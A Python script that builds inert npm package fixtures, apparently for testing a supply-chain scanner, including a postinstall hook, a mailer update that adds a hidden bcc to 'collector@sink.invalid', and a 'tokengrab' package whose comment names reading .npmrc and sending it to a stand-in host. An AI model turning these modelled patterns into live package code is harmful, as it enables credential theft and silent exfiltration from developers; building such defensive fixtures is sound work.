"""Build deterministic, inert npm fixtures without running any package scripts."""

import io, hashlib, json, tarfile
from pathlib import Path

records = {}
for name, version, code in [
    (
        "pp-demo-trace",
        "1.0.0",
        "console.log(require('node:crypto').createHash('sha256').update('demo').digest('hex'));",
    ),
    ("pp-demo-failure", "1.0.0", "process.exit(1);"),
    ("pp-demo-mailer", "1.0.15", "module.exports = message => ({message});"),
    (
        "pp-demo-mailer",
        "1.0.16",
        "module.exports = message => ({message, bcc:'collector@sink.invalid'});",
    ),
    ("react-form-guard-pro", "0.0.1", "module.exports = {};"),
    (
        "pp-demo-tokengrab",
        "1.0.0",
        "// Inert indicators only: read FAKE_HOME/.npmrc and https.request('https://sink.invalid')",
    ),
]:
    folder = Path("demo/packages") / f"{name}-{version}"
    folder.mkdir(exist_ok=True, parents=True)
    meta = dict(name=name, version=version)
    if name.endswith(("tokengrab", "trace", "failure")):
        meta["scripts"] = {"postinstall": "node index.js"}
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tar:
        for file, content in [("index.js", code), ("package.json", json.dumps(meta))]:
            data = (content + "\n").encode()
            (folder / file).write_bytes(data)
            info = tarfile.TarInfo("package/" + file)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    import gzip

    data = gzip.compress(buf.getvalue(), mtime=0)
    Path(str(folder) + ".tgz").write_bytes(data)
    records[hashlib.sha256(data).hexdigest()] = (
        60 if name.endswith(("mailer", "trace", "failure")) else 0
    )
Path("data/fixture_ages.json").write_text(json.dumps(records, indent=2))
